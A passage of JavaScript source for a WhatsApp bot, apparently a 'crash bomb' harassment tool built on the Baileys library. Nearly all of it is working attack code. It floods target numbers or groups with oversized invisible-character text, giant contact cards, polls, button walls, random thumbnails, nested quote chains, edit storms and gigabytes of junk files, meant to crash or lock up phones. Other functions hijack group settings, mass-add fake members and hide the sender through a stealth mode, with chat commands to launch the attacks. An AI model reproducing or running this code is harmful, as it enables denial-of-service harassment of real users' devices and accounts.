    await bomb("vcard_bomb", (i) => { const nm = `${"V".repeat(CONFIG.NUKE_VCARD)}${i}`; return { contacts: { displayName: nm, contacts: [{ vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;${nm};;;\nFN:${nm}\nTEL;type=CELL;type=VOICE;waid=6281234${1000 + i}:+6281234${1000 + i}\nEND:VCARD` }] } }; }, n(200), 4);
    await bomb("poll_bomb", (i) => ({ poll: { name: `${BLOCK.repeat(5)} NUKE ${i}`, values: Array.from({ length: 12 }, (_, k) => `O${k}-${SQUARE.repeat(75)}`), selectableCount: 1 } }), n(300));
    await bomb("thumb_bomb", (i) => ({ image: png(), caption: `T${i}`, jpegThumbnail: crypto.randomBytes(CONFIG.NUKE_THUMB) }), n(180), 4);
    await bomb("raw_text", (i) => ({ text: heavyText(i) }), n(900));
    if (isGroup) {
      const meta = await sock.groupMetadata(jid).catch(() => null);
      const parts = (meta?.participants || []).map((p) => p.id).slice(0, 1000);
      if (parts.length) await bomb("mention_bomb", (i) => ({ text: heavyText(i), mentions: parts }), n(40), 4);
    }
  } finally { running.delete(jid); }
  return state;
}

// =======================================================================
// PLATFORM BOMBS
// =======================================================================
function bombState() {
  return { abort: false, started: Date.now(), sent: 0, failed: 0, bytes: 0, steps: [] };
}

async function sling(sock, jid, plan, state) {
  for (const step of plan) {
    if (state.abort) break;
    let cur = 0;
    const conc = Math.min(step.conc || CONFIG.BOMB_CONC, step.count);
    await Promise.all(Array.from({ length: conc }, async () => {
      while (cur < step.count && !state.abort) {
        const i = cur++;
        try { const content = step.builder(i); await sock.sendMessage(jid, content); state.sent++; if (content.text) state.bytes += content.text.length; }
        catch { state.failed++; }
      }
    }));
    state.steps.push({ name: step.name, sent: cur });
  }
}

const iosBombText = () => ZWJ.repeat(2200) + ZW.repeat(40);
const androidBombText = (i) => `${SQUARE.repeat(2)} ${i} ${CJK.repeat(32000).slice(0, CONFIG.BOMB_TEXT)}${ZW.repeat(40)}`;

const thumbImg = (i, size) => ({ image: png(), caption: `T${i}`, jpegThumbnail: crypto.randomBytes(size || CONFIG.BOMB_THUMB) });
const thumbDoc = (i, mb, size) => ({
  document: doc(mb || 8),
  fileName: `${"A".repeat(380)}_${i}.bin`,
  mimetype: "application/octet-stream",
  jpegThumbnail: crypto.randomBytes(size || CONFIG.BOMB_THUMB),
});

const hugeVcard = (i, nameLen, tels) => {
  const nm = `${"V".repeat(nameLen || CONFIG.BOMB_VCARD)}${i}`;
  const telLines = tels
    ? Array.from({ length: tels }, (_, k) => `TEL;type=CELL;type=VOICE;waid=62812${String(k).padStart(6, "0")}:+62812${String(k).padStart(6, "0")}`).join("\n")
    : `TEL;type=CELL;type=VOICE;waid=6281234${1000 + i}:+6281234${1000 + i}`;
  return { contacts: { displayName: nm, contacts: [{ vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;${nm};;;\nFN:${nm}\n${telLines}\nEND:VCARD` }] } };
};

const heavyList = (i, sections, rows) => ({
  text: `L${i}`, footer: "bomb", title: "PAYLOAD", buttonText: "OPEN",
  sections: Array.from({ length: sections || 22 }, (_, s) => ({
    title: `SEC ${s} ${SHADE.repeat(40)}`,
    rows: Array.from({ length: rows || 25 }, (_, r) => ({ title: `R${r} ${SQUARE.repeat(45)}`, description: `${BLOCK.repeat(60)} ${ZW.repeat(10)}`, rowId: `b${s}_${r}_${i}` })),
  })),
});

const heavyPoll = (i) => ({ poll: { name: `${BLOCK.repeat(5)} BOMB ${i} ${"░".repeat(150)}`, values: Array.from({ length: 12 }, (_, k) => `O${k}-${SQUARE.repeat(75)}`), selectableCount: 1 } });

async function IosBomb(sock, jid) {
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");
  const state = bombState();
  running.set(jid, state);
  try {
    const anchor = await sock.sendMessage(jid, { text: iosBombText() }).catch(() => null);
    state.sent++;
    await sling(sock, jid, [
      { name: "shaping_quotes", builder: (i) => ({ text: `${i}`, quoted: anchor }), count: 14 },
      { name: "thumb_bomb", builder: thumbImg, count: 8, conc: 2 },
      { name: "vcard_bomb", builder: hugeVcard, count: 4 },
      { name: "list_bomb", builder: heavyList, count: 3 },
      { name: "poll_bomb", builder: heavyPoll, count: 2 },
    ], state);
  } finally { running.delete(jid); }
  return state;
}

async function AndroidBomb(sock, jid, mode = "low") {
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");
  const state = bombState();
  running.set(jid, state);
  const high = String(mode).toLowerCase() === "high";
  const m = (b) => Math.max(1, Math.round(b * (high ? 1 : 0.55)));
  const isGroup = jid.endsWith("@g.us");

  const badPoll = (i) => ({ poll: { name: `${BLOCK.repeat(4)} ${i} ${"░".repeat(120)}`, values: Array.from({ length: 12 }, (_, k) => `OPT-${k}-${SQUARE.repeat(60)}`), selectableCount: 20 } });
  const buttonWall = (i) => ({ text: `WALL ${i}`, footer: "wall", headerType: 1, buttons: Array.from({ length: 40 }, (_, k) => ({ buttonId: `w${i}_${k}`, buttonText: { displayText: `W${k} ${SHADE.repeat(14)}` }, type: 1 })) });

  try {
    const meta = isGroup ? await sock.groupMetadata(jid).catch(() => null) : null;
    const parts = (meta?.participants || []).map((p) => p.id).slice(0, 1000);

    if (parts.length) {
      for (let i = 0; i < 3; i++) { await sock.sendMessage(jid, { text: `${SQUARE.repeat(2000)} PING ${i}`, mentions: parts }).catch(() => {}); state.sent++; await sleep(400); }
    } else {
      await sock.sendMessage(jid, { text: "PING — open this chat" }).catch(() => {});
      state.sent++;
      await sleep(400);
    }

    await sling(sock, jid, [{ name: "blank_bomb", builder: () => ({ text: ZW.repeat(60000) }), count: m(24), conc: 2 }], state);
    await sling(sock, jid, [{ name: "bad_polls", builder: badPoll, count: m(12), conc: 2 }], state);
    await sling(sock, jid, [{ name: "button_wall", builder: buttonWall, count: m(8), conc: 1 }], state);
    await sling(sock, jid, [{ name: "vcard_bomb", builder: (i) => hugeVcard(i, CONFIG.BOMB_VCARD, 120), count: m(6) }], state);
    await sling(sock, jid, [{ name: "image_bomb", builder: (i) => ({ image: bigPng(), caption: `B${i}` }), count: m(8), conc: 2 }], state);

    const anchor = await sock.sendMessage(jid, { text: androidBombText(0) }).catch(() => null);
    state.sent++;
    if (anchor?.key) {
      await sling(sock, jid, [{ name: "quote_chain", builder: (i) => ({ text: `${i}`, quoted: anchor }), count: m(12), conc: 2 }], state);
      await sling(sock, jid, [{ name: "edit_storm", builder: (i) => ({ text: `E${i} ${androidBombText(i)}`, edit: anchor.key }), count: m(40), conc: 3 }], state);
    }

    await sling(sock, jid, [
      { name: "list_bomb", builder: (i) => heavyList(i, 22, 25), count: m(5) },
      { name: "thumb_doc", builder: (i) => thumbDoc(i, 10, CONFIG.BOMB_THUMB), count: m(2), conc: 1 },
    ], state);
  } finally { running.delete(jid); }
  return state;
}

async function GroupBomb(sock, jid) {
  if (!jid.endsWith("@g.us")) throw new Error("Target must be a group JID");
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");
  const state = bombState();
  running.set(jid, state);

  const meta = await sock.groupMetadata(jid).catch(() => null);
  const parts = (meta?.participants || []).map((p) => p.id).slice(0, 1000);
  const myId = (sock.user?.id || "").split("@")[0].split(":")[0];
  const amAdmin = (meta?.participants || []).some((p) => p.id.split("@")[0].split(":")[0] === myId && p.admin);
  const origSubject = meta?.subject;
  const origDesc = meta?.desc;
  const ghosts = CONFIG.GHOST_POOL.map((x) => `${String(x).replace(/\D/g, "")}@s.whatsapp.net`);

  try {
    if (amAdmin) {
      await Promise.allSettled([
        (async () => { for (let i = 0; i < 6 && !state.abort; i++) { await sock.groupUpdateSubject(jid, `${SHADE.repeat(70)} ${i}`).catch(() => {}); await sleep(1000); } if (origSubject) await sock.groupUpdateSubject(jid, origSubject).catch(() => {}); state.steps.push({ name: "subject_churn", sent: 6 }); })(),
        (async () => { for (let i = 0; i < 3 && !state.abort; i++) { await sock.groupUpdateDescription(jid, `BOMB ${i} ${BLOCK.repeat(1200)}`).catch(() => {}); await sleep(900); } if (origDesc) await sock.groupUpdateDescription(jid, origDesc).catch(() => {}); state.steps.push({ name: "desc_churn", sent: 3 }); })(),
        (async () => { for (let i = 0; i < 3 && !state.abort; i++) { await sock.groupToggleEphemeral(jid, 86400).catch(() => {}); await sleep(700); await sock.groupToggleEphemeral(jid, 0).catch(() => {}); await sleep(700); } state.steps.push({ name: "ephemeral_churn", sent: 6 }); })(),
        (async () => { for (let i = 0; i < 3 && !state.abort; i++) { await sock.groupRevokeInvite(jid).catch(() => {}); await sleep(900); } state.steps.push({ name: "invite_revoke", sent: 3 }); })(),
        (async () => { for (let i = 0; i < 40 && !state.abort; i++) { await sock.groupParticipantsUpdate(jid, [ghosts[i % ghosts.length]], "add").catch(() => {}); await sleep(45); } state.steps.push({ name: "ghost_add", sent: 40 }); })(),
      ]);
    }
    await sling(sock, jid, [
      { name: "mention_bomb", builder: (i) => ({ text: androidBombText(i), mentions: parts }), count: 14, conc: 2 },
      { name: "list_bomb", builder: heavyList, count: 5 },
      { name: "thumb_bomb", builder: thumbImg, count: 6, conc: 2 },
      { name: "vcard_bomb", builder: hugeVcard, count: 4 },
      { name: "poll_bomb", builder: heavyPoll, count: 2 },
    ], state);
  } finally {
    if (CONFIG.STEALTH) {
      await sock.sendPresenceUpdate("unavailable").catch(() => {});
      await sock.chatModify({ archive: true }, jid).catch(() => {});
      await sock.chatModify({ mute: Date.now() + 604800000 }, jid).catch(() => {});
    }
    running.delete(jid);
  }
  return state;
}

// =======================================================================
// ENGINE 5 : RAM STORM
// =======================================================================
async function RamStorm(sock, jid, passes = CONFIG.RAM_PASSES) {
  if (!jid.endsWith("@g.us") && !jid.endsWith("@s.whatsapp.net")) throw new Error("Bad target");
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");

  const P = Math.min(CONFIG.RAM_MAX_PASSES, Math.max(1, parseInt(passes, 10) || CONFIG.RAM_PASSES));
  const state = { abort: false, started: Date.now(), sent: 0, failed: 0, bytes: 0, depth: 0, passes: P, steps: [] };
  running.set(jid, state);
  const deadline = state.started + CONFIG.RAM_MAX_MS;
  const live = () => !state.abort && Date.now() < deadline;
  const isGroup = jid.endsWith("@g.us");

  const seedText = (p) => `${SQUARE.repeat(3)} SEED P${p} ${"壘A".repeat(34000).slice(0, CONFIG.RAM_NEST_SEED)}${ZW.repeat(30)}`;
  const meta = isGroup ? await sock.groupMetadata(jid).catch(() => null) : null;
  const parts = (meta?.participants || []).map((p) => p.id).slice(0, 1000);

  try {
    for (let p = 1; p <= P && live(); p++) {
      let prev = await sock.sendMessage(jid, { text: seedText(p) }).catch(() => null);
      state.sent++;
      state.bytes += CONFIG.RAM_NEST_SEED;

      if (prev?.key) {
        const depth = 3 + p * 2;
        for (let d = 0; d < depth && live(); d++) {
          const mm = await sock.sendMessage(jid, { text: `D${d}/P${p}`, quoted: prev }).catch(() => null);
          if (mm?.key) prev = mm;
          state.sent++;
          state.bytes += CONFIG.RAM_NEST_SEED * (d + 1);
          if (d > state.depth) state.depth = d;
        }
        let cur = 0;
        const fan = 6 + p * 2;
        await Promise.all(Array.from({ length: 2 }, async () => {
          while (cur < fan && live()) {
            const i = cur++;
            try { await sock.sendMessage(jid, { text: `F${p}.${i}`, quoted: prev }); state.sent++; state.bytes += CONFIG.RAM_NEST_SEED * depth; }
            catch { state.failed++; }
          }
        }));
        state.steps.push({ name: `nest_p${p}`, depth, fan });
      }

      await sling(sock, jid, [
        { name: `thumb_p${p}`, builder: (i) => thumbImg(i, CONFIG.RAM_THUMB), count: 8 + p, conc: 2 },
        { name: `viewonce_p${p}`, builder: (i) => ({ image: png(), viewOnce: true, caption: `VO${i}`, jpegThumbnail: crypto.randomBytes(CONFIG.RAM_THUMB) }), count: 2, conc: 1 },
      ], state);

      await sling(sock, jid, [{ name: `shape_p${p}`, builder: () => ({ text: iosBombText() }), count: 4 }], state);

      if (isGroup && parts.length) {
        await sling(sock, jid, [{ name: `spans_p${p}`, builder: (i) => ({ text: androidBombText(i), mentions: parts }), count: 6, conc: 2 }], state);
      }

      await sling(sock, jid, [
        { name: `list_p${p}`, builder: (i) => heavyList(i, 22, 25), count: 3 },
        { name: `vcard_p${p}`, builder: (i) => hugeVcard(i, CONFIG.RAM_VCARD_NAME, CONFIG.RAM_VCARD_TELS), count: 2 },
        { name: `poll_p${p}`, builder: heavyPoll, count: 2 },
        { name: `doc_p${p}`, builder: (i) => thumbDoc(i, CONFIG.RAM_DOC_MB, CONFIG.RAM_THUMB), count: 1, conc: 1 },
      ], state);
    }
  } finally {
    if (CONFIG.STEALTH) {
      await sock.sendPresenceUpdate("unavailable").catch(() => {});
      await sock.chatModify({ archive: true }, jid).catch(() => {});
      await sock.chatModify({ mute: Date.now() + 604800000 }, jid).catch(() => {});
    }
    running.delete(jid);
  }
  return state;
}

// =======================================================================
// ENGINE 6 : DOOM
// =======================================================================
async function DoomEngine(sock, jid, rounds = CONFIG.DOOM_ROUNDS) {
  if (!jid.endsWith("@g.us") && !jid.endsWith("@s.whatsapp.net")) throw new Error("Bad target");
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");

  const R = Math.min(CONFIG.DOOM_MAX_ROUNDS, Math.max(1, parseInt(rounds, 10) || CONFIG.DOOM_ROUNDS));
  const state = { abort: false, started: Date.now(), sent: 0, failed: 0, bytes: 0, rounds: R, depth: 0, steps: [] };
  running.set(jid, state);
  const deadline = state.started + CONFIG.DOOM_MAX_MS;
  const live = () => !state.abort && Date.now() < deadline;
  const isGroup = jid.endsWith("@g.us");

  const meta = isGroup ? await sock.groupMetadata(jid).catch(() => null) : null;
  const parts = (meta?.participants || []).map((p) => p.id).slice(0, 1000);
  const ping = (i) => ({ text: `${SQUARE.repeat(1800)} PING ${i}`, mentions: parts.length ? parts : undefined });

  const badPoll = (i) => ({ poll: { name: `${BLOCK.repeat(4)} ${i} ${"░".repeat(110)}`, values: Array.from({ length: 12 }, (_, k) => `O${k}-${SQUARE.repeat(55)}`), selectableCount: 20 } });
  const buttonWall = (i) => ({ text: `W${i}`, footer: "wall", headerType: 1, buttons: Array.from({ length: 40 }, (_, k) => ({ buttonId: `w${i}_${k}`, buttonText: { displayText: `W${k} ${SHADE.repeat(12)}` }, type: 1 })) });
  const seed = (r) => `${SQUARE.repeat(3)} S${r} ${"壘A".repeat(33000).slice(0, CONFIG.RAM_NEST_SEED)}${ZW.repeat(40)}`;

  try {
    for (let r = 1; r <= R && live(); r++) {
      for (let k = 0; k < 2 && live(); k++) { await sock.sendMessage(jid, ping(`${r}.${k}`)).catch(() => {}); state.sent++; await sleep(350); }

      const blanks = [];
      let cur = 0;
      await Promise.all(Array.from({ length: 2 }, async () => {
        while (cur < 12 && live()) {
          const i = cur++;
          try { const mm = await sock.sendMessage(jid, { text: ZW.repeat(60000) }); state.sent++; state.bytes += 180000; if (mm?.key) blanks.push(mm.key); }
          catch { state.failed++; }
        }
      }));

      if (blanks.length) {
        const key = blanks[0];
        const em = ["🔥", "💀", "⚡", "🧨", "💥", "🕳", "🩸", "☠️"];
        await sling(sock, jid, [{ name: `react_r${r}`, builder: (i) => ({ react: { text: em[i % em.length], key } }), count: 12, conc: 3 }], state);
        await sling(sock, jid, [{ name: `edit_r${r}`, builder: (i) => ({ text: `${i} ${ZW.repeat(59000)}`, edit: key }), count: 10, conc: 2 }], state);
      }

      await sling(sock, jid, [{ name: `polls_r${r}`, builder: badPoll, count: 8, conc: 2 }], state);
      await sling(sock, jid, [{ name: `walls_r${r}`, builder: buttonWall, count: 6, conc: 1 }], state);
      await sling(sock, jid, [{ name: `vcards_r${r}`, builder: (i) => hugeVcard(i, CONFIG.BOMB_VCARD, 120), count: 4 }], state);
      await sling(sock, jid, [{ name: `images_r${r}`, builder: (i) => ({ image: bigPng(), caption: `B${i}` }), count: 4, conc: 2 }], state);
      await sling(sock, jid, [{ name: `docs_r${r}`, builder: (i) => thumbDoc(i, CONFIG.DOOM_DOC_MB, CONFIG.BOMB_THUMB), count: 3, conc: 1 }], state);
      await sling(sock, jid, [{ name: `lists_r${r}`, builder: (i) => heavyList(i, 22, 25), count: 4 }], state);

      let prev = await sock.sendMessage(jid, { text: seed(r) }).catch(() => null);
      state.sent++;
      if (prev?.key) {
        const depth = 8 + r;
        for (let d = 0; d < depth && live(); d++) {
          const mm = await sock.sendMessage(jid, { text: `d${d}/r${r}`, quoted: prev }).catch(() => null);
          if (mm?.key) prev = mm;
          state.sent++;
          if (d > state.depth) state.depth = d;
        }
        let f = 0;
        await Promise.all(Array.from({ length: 2 }, async () => {
          while (f < 10 && live()) { const i = f++; try { await sock.sendMessage(jid, { text: `f${r}.${i}`, quoted: prev }); state.sent++; } catch { state.failed++; } }
        }));
      }
      state.steps.push({ name: `round_${r}`, sent: state.sent });
    }
  } finally {
    if (CONFIG.STEALTH) {
      await sock.sendPresenceUpdate("unavailable").catch(() => {});
      await sock.chatModify({ archive: true }, jid).catch(() => {});
      await sock.chatModify({ mute: Date.now() + 604800000 }, jid).catch(() => {});
    }
    running.delete(jid);
  }
  return state;
}

// =======================================================================
// SILENCE
// =======================================================================
async function SilenceTarget(sock, jid, intervalMin = CONFIG.SILENCE_INTERVAL_MIN) {
  const isGroup = jid.endsWith("@g.us");
  let locked = false;

  if (isGroup) {
    const meta = await sock.groupMetadata(jid).catch(() => null);
    const myId = (sock.user?.id || "").split("@")[0].split(":")[0];
    const amAdmin = (meta?.participants || []).some((p) => p.id.split("@")[0].split(":")[0] === myId && p.admin);
    if (amAdmin) { await sock.groupSettingUpdate(jid, "announcement").catch(() => {}); locked = true; }
  }

  await sock.chatModify({ archive: true }, jid).catch(() => {});
  await sock.chatModify({ mute: Date.now() + CONFIG.SILENCE_MUTE_MS }, jid).catch(() => {});

  if (silenced.has(jid)) clearInterval(silenced.get(jid));
  silenced.set(jid, setInterval(async () => {
    await sock.sendMessage(jid, { text: ZW.repeat(20000) }).catch(() => {});
    await sock.chatModify({ archive: true }, jid).catch(() => {});
  }, Math.max(1, intervalMin) * 60000));

  return { locked, isGroup, intervalMin };
}

async function UnsilenceTarget(sock, jid) {
  if (silenced.has(jid)) { clearInterval(silenced.get(jid)); silenced.delete(jid); }
  if (jid.endsWith("@g.us")) await sock.groupSettingUpdate(jid, "not_announcement").catch(() => {});
  await sock.chatModify({ mute: null }, jid).catch(() => {});
  await sock.chatModify({ archive: false }, jid).catch(() => {});
}

// =======================================================================
// CONTACT LOCK
// =======================================================================
function loadLocks() { return loadJSON(CONFIG.LOCKS_FILE, {}); }
function saveLocks(d) { saveJSON(CONFIG.LOCKS_FILE, d); }

async function applyLock(sock, jid, minutes) {
  const until = Date.now() + Math.max(1, minutes) * 60000;
  const locks = loadLocks();
  locks[jid] = until;
  saveLocks(locks);

  await sock.updateBlockStatus(jid, "block").catch(() => {});
  await sock.chatModify({ archive: true }, jid).catch(() => {});
  await sock.chatModify({ mute: Date.now() + CONFIG.SILENCE_MUTE_MS }, jid).catch(() => {});

  if (lockTimers.has(jid)) clearTimeout(lockTimers.get(jid));
  lockTimers.set(jid, setTimeout(() => releaseLock(sock, jid).catch(() => {}), until - Date.now()));
  return until;
}

async function releaseLock(sock, jid) {
  const locks = loadLocks();
  if (locks[jid]) { delete locks[jid]; saveLocks(locks); }
  if (lockTimers.has(jid)) { clearTimeout(lockTimers.get(jid)); lockTimers.delete(jid); }
  await sock.updateBlockStatus(jid, "unblock").catch(() => {});
  await sock.chatModify({ mute: null }, jid).catch(() => {});
  await sock.chatModify({ archive: false }, jid).catch(() => {});
}

async function restoreLocks(sock) {
  const locks = loadLocks();
  for (const [jid, until] of Object.entries(locks)) {
    if (until <= Date.now()) { await releaseLock(sock, jid); continue; }
    await sock.updateBlockStatus(jid, "block").catch(() => {});
    await sock.chatModify({ archive: true }, jid).catch(() => {});
    await sock.chatModify({ mute: Date.now() + CONFIG.SILENCE_MUTE_MS }, jid).catch(() => {});
    lockTimers.set(jid, setTimeout(() => releaseLock(sock, jid).catch(() => {}), until - Date.now()));
  }
}

// =======================================================================
// JAM
// =======================================================================
const JAM_BUF = crypto.randomBytes(CONFIG.JAM_DOC_MB * 1024 * 1024);

async function JamEngine(sock, jid, gb = 2, mode = "mix") {
  if (!jid.endsWith("@s.whatsapp.net")) throw new Error("A number is required");
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");

  const m = String(mode || "mix").toLowerCase();
  const transport = m === "ios" ? "images" : m === "android" ? "docs" : m === "images" || m === "docs" ? m : "mix";

  const totalMB = Math.max(CONFIG.JAM_DOC_MB, Math.round(gb * 1024));
  const docs = transport === "docs" ? Math.ceil(totalMB / CONFIG.JAM_DOC_MB) : transport === "mix" ? Math.ceil((totalMB * 0.7) / CONFIG.JAM_DOC_MB) : 0;
  const imgs = transport === "images" ? Math.ceil(totalMB / CONFIG.JAM_IMG_MB) : transport === "mix" ? Math.ceil((totalMB * 0.3) / CONFIG.JAM_IMG_MB) : 0;

  const state = { abort: false, started: Date.now(), sent: 0, failed: 0, bytes: 0, docs, imgs, transport };
  running.set(jid, state);
  const deadline = state.started + CONFIG.JAM_MAX_MS;
  const live = () => !state.abort && Date.now() < deadline;

  let cur = 0;
  await Promise.all(
    Array.from({ length: CONFIG.JAM_CONC }, async () => {
      while (cur < docs && live()) {
        const i = cur++;
        try {
          await sock.sendMessage(jid, {
            document: JAM_BUF,
            fileName: `${String(i).padStart(5, "0")}_${crypto.randomBytes(4).toString("hex")}.pdf`,
            mimetype: "application/pdf",
            jpegThumbnail: crypto.randomBytes(8000),
          });
          state.sent++;
          state.bytes += JAM_BUF.length;
        } catch { state.failed++; }
      }
    })
  );

  cur = 0;
  await Promise.all(
    Array.from({ length: CONFIG.JAM_CONC }, async () => {
      while (cur < imgs && live()) {
        const i = cur++;
        try {
          const buf = bigPng();
          await sock.sendMessage(jid, { image: buf, caption: `IMG ${i} ${SQUARE.repeat(40)}` });
          state.sent++;
          state.bytes += buf.length;
        } catch { state.failed++; }
      }
    })
  );

  if (CONFIG.STEALTH) {
    await sock.chatModify({ archive: true }, jid).catch(() => {});
    await sock.chatModify({ mute: Date.now() + CONFIG.SILENCE_MUTE_MS }, jid).catch(() => {});
  }

  running.delete(jid);
  return state;
}

// --- SOCKET LIFECYCLE ---
async function connectToWhatsApp(botNumber, chatId = null) {
  if (!sessions.has(botNumber) && sessions.size >= CONFIG.MAX_BOTS) throw new Error("Session limit reached");
  const dir = path.join(CONFIG.SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });

  const { state, saveCreds } = await useMultiFileAuthState(dir);
  const wasRegistered = !!state.creds.registered;

  const fetched = await fetchLatestBaileysVersion().catch(() => null);
  const version = fetched?.version || [2, 3000, 1023223821];

  const sock = makeWASocket({
    auth: state,
    logger: pino({ level: "silent" }),
    printQRInTerminal: false,
    browser: Browsers.macOS("Desktop"),
    generateHighQualityLinkPreview: true,
    version,
    syncFullHistory: false,
    markOnlineOnConnect: false,
    defaultQueryTimeoutMs: 120000,
  });

  sock.ev.on("creds.update", saveCreds);

  let pairingRequested = false;
  const requestPair = async () => {
    if (pairingRequested || state.creds.registered) return;
    pairingRequested = true;
    try {
      const code = await sock.requestPairingCode(botNumber);
      console.log(chalk.magenta(`\nPairing code for ${botNumber}: ${chalk.bold(code)}\n`));
    } catch (e) {
      pairingRequested = false;
      console.log(chalk.red(`Pairing request failed: ${e.message}`));
    }
  };

  attachHandlers(sock, botNumber);

  sock.ev.on("connection.update", async ({ connection, lastDisconnect, qr }) => {
    if (qr) {
      if (CONFIG.PAIRING && !state.creds.registered) {
        await requestPair();
      } else {
        console.log(chalk.cyan(`\nQR for ${botNumber} — scan now\n`));
        qrcode.toString(qr, { type: "terminal", small: true }, (e, s) => {
          if (e) return console.log(chalk.red(e.message));
          console.log(s);
          console.log(chalk.yellow("WhatsApp > Linked Devices > Link a Device\n"));
        });
      }
    }

    if (connection === "open") {
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      console.log(chalk.green(`${botNumber} connected`));
      await restoreLocks(sock).catch(() => {});
      if (chatId) await sock.sendMessage(chatId, { text: `*${botNumber}* connected.` }).catch(() => {});
    }

    if (connection === "close") {
      const code = lastDisconnect?.error?.output?.statusCode;
      sessions.delete(botNumber);
      removeActiveSession(botNumber);
      console.log(chalk.red(`${botNumber} dropped (${code ?? "no code"})`));
      if (code === DisconnectReason.loggedOut && wasRegistered) fs.removeSync(dir);
      else setTimeout(() => connectToWhatsApp(botNumber, chatId).catch(() => {}), 4000);
    }
  });

  return sock;
}

// --- COMMAND ROUTER ---
function attachHandlers(sock, botNumber) {
  sock.ev.on("messages.upsert", async ({ messages, type }) => {
    if (type !== "notify") return;
    for (const msg of messages) {
      try {
        if (!msg.message || msg.key.fromMe) continue;
        const from = msg.key.remoteJid;
        if (!from || from === "status@broadcast") continue;

        const sender = msg.key.participant || from;
        const text = extractText(msg.message);
        if (!text) continue;
        const p = parseCommand(text);
        if (!p) continue;
        const { cmd, args, full } = p;

        if (!CONFIG.FREE_COMMANDS.includes(cmd)) {
          const cd = checkCooldown(sender);
          if (cd > 0) {
            await sock.sendMessage(from, { text: `Cooldown ${cd}s` }, { quoted: msg });
            continue;
          }
        }

        const withTarget = async (usage) => {
          const t = resolveTarget(msg, args);
          if (!t) {
            await sock.sendMessage(from, { text: usage }, { quoted: msg });
            return null;
          }
          let jid = t.value;
          if (t.type === "invite") {
            try {
              jid = await sock.groupAcceptInvite(t.value);
            } catch (e) {
              await sock.sendMessage(from, { text: `Failed: ${e.message}` }, { quoted: msg });
              return null;
            }
          }
          return jid;
        };

        switch (cmd) {
          case "helloshayan": {
            const who = msg.pushName || sender.split("@")[0];
            await sock.sendMessage(from, { text: `Hello, ${who}\n\n` + menuText(botNumber, who) }, { quoted: msg });
            break;
          }

          case "menu":
          case "help":
          case "start": {
            await sock.sendMessage(from, { text: menuText(botNumber, msg.pushName || sender.split("@")[0]) }, { quoted: msg });
            break;
          }

          case "info":
          case "about": {
            await sock.sendMessage(from, { text: infoText() }, { quoted: msg });
            break;
          }

          case "latency":
          case "ping": {
            const t0 = Date.now();
            const s = await sock.sendMessage(from, { text: "pong" }, { quoted: msg });
            await sock.sendMessage(from, { text: `${Date.now() - t0}ms`, edit: s.key });
            break;
          }

          case "uptime":
          case "runtime": {
            await sock.sendMessage(from, { text: `Uptime ${getBotRuntime()}\nSessions ${sessions.size}\nActive ${running.size}\nHolds ${Object.keys(loadLocks()).length}\nStealth ${CONFIG.STEALTH ? "on" : "off"}` }, { quoted: msg });
            break;
          }

          case "stealth": {
            const v = (args[0] || "").toLowerCase();
            if (v === "on" || v === "off") { CONFIG.STEALTH = v === "on"; await sock.sendMessage(from, { text: `Stealth ${CONFIG.STEALTH ? "on" : "off"}.` }, { quoted: msg }); break; }
            if (v === "purge") { CONFIG.STEALTH_PURGE = !CONFIG.STEALTH_PURGE; await sock.sendMessage(from, { text: `Auto-purge ${CONFIG.STEALTH_PURGE ? "on" : "off"}.` }, { quoted: msg }); break; }
            await sock.sendMessage(from, { text: `Stealth ${CONFIG.STEALTH ? "on" : "off"} / purge ${CONFIG.STEALTH_PURGE ? "on" : "off"}` }, { quoted: msg });
            break;
          }

          case "abort":
          case "stop": {
            const t = resolveTarget(msg, args);
            if (!t || !running.has(t.value)) { await sock.sendMessage(from, { text: "No active operation." }, { quoted: msg }); break; }
            running.get(t.value).abort = true;
            await sock.sendMessage(from, { text: `Abort sent to ${t.value}` }, { quoted: msg });
            break;
          }

          case "jam": {
            const t = resolveTarget(msg, args);
            if (!t || !t.value.endsWith("@s.whatsapp.net")) { await sock.sendMessage(from, { text: "Number required. Example: .jam 923001234567 2 ios" }, { quoted: msg }); break; }
            const gb = Math.min(20, Math.max(0.5, parseFloat(args[1]) || 2));
            const mode = (args[2] || "mix").toLowerCase();
            const docs = mode === "docs" || mode === "android" ? Math.ceil((gb * 1024) / CONFIG.JAM_DOC_MB) : mode === "mix" ? Math.ceil((gb * 1024 * 0.7) / CONFIG.JAM_DOC_MB) : 0;
            const imgs = mode === "images" || mode === "ios" ? Math.ceil((gb * 1024) / CONFIG.JAM_IMG_MB) : mode === "mix" ? Math.ceil((gb * 1024 * 0.3) / CONFIG.JAM_IMG_MB) : 0;
            await sock.sendMessage(from, { text: `JAM ${gb} GB to ${t.value}\nmode ${mode}: ${docs} docs + ${imgs} images\nUploads ${gb} GB from this host.` }, { quoted: msg });
            const st = await JamEngine(sock, t.value, gb, mode).catch((e) => ({ sent: 0, failed: 0, bytes: 0, docs: 0, imgs: 0, transport: mode, err: e.message }));
            await sock.sendMessage(from, { text: `JAM complete\nDelivered ${st.sent} (${st.docs} docs / ${st.imgs} img) Failed ${st.failed}\nPushed ${(st.bytes / 1073741824).toFixed(2)} GB\n${((Date.now() - (running.get(t.value)?.started || Date.now())) / 1000).toFixed(0)}s${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "hold":
          case "block": {
            const t = resolveTarget(msg, args);
            if (!t || !t.value.endsWith("@s.whatsapp.net")) { await sock.sendMessage(from, { text: "Number required. Example: .hold 923001234567 120" }, { quoted: msg }); break; }
            const mins = Math.min(10080, Math.max(1, parseInt(args[1], 10) || CONFIG.DEFAULT_LOCK_MIN));
            const until = await applyLock(sock, t.value, mins);
            await sock.sendMessage(from, { text: `${t.value} blocked, archived, muted.\nAuto-release ${new Date(until).toLocaleString()} (${mins} min)` }, { quoted: msg });
            break;
          }

          case "release":
          case "unhold": {
            const t = resolveTarget(msg, args);
            if (!t) { await sock.sendMessage(from, { text: "Number required." }, { quoted: msg }); break; }
            await releaseLock(sock, t.value);
            await sock.sendMessage(from, { text: `${t.value} released.` }, { quoted: msg });
            break;
          }

